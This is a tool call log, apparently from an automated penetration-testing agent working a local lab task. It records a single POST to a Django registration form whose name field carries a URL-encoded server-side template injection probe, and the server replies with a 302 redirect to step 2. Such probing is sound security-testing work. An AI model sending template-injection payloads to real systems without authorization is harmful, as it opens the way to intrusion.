# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: post_django_control_ssti_step1
- **Call ID**: 3IfC7mzKoXhy7MWTcRgxvF2Err3

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: csrfmiddlewaretoken=0ewz184ZeBmZ6BUeqiWp2my4tEe2v5NXgssgyCdDuEiMk9HCfWlW1AMUxKBkSg3r&name=%7B%25+if+1%3D%3D1+%25%7DSSTI_CONFIRMED%7B%25+endif+%25%7D&password=SstiTest123!
headers: |-
    Content-Type: application/x-www-form-urlencoded
    Cookie: csrftoken=qo6RHEjOqd6XoIXyZOzH9oo0egxsxlqE
    Referer: http://127.0.0.1:32795/accounts/register/step1/
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32795/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32795/accounts/register/step1/)
[info] request packet (545 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32795
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: csrftoken=qo6RHEjOqd6XoIXyZOzH9oo0egxsxlqE
Referer: http://127.0.0.1:32795/accounts/register/step1/
Content-Length: 170

csrfmiddlewaretoken=0ewz184ZeBmZ6BUeqiWp2my4tEe2v5NXgssgyCdDuEiMk9HCfWlW1AMUxKBkSg3r&name=%7B%25+if+1%3D%3D1+%25%7DSSTI_CONFIRMED%7B%25+endif+%25%7D&password=SstiTest123!
[info] remote 127.0.0.1:32795 is open
[info] dns: 265ns, connect: 367.429µs, server: 18.079871ms, total: 19.39004ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:545] saved to /home/djx/yakit-projects/temp/http-request-3659149766.txt
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-2817847736.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 03 Dec 2026 03:14:30 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=9hy77a4lnzvpv6u5kw7puasw2txdpzv2; expires=Thu, 03 Dec 2026 03:14:30 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
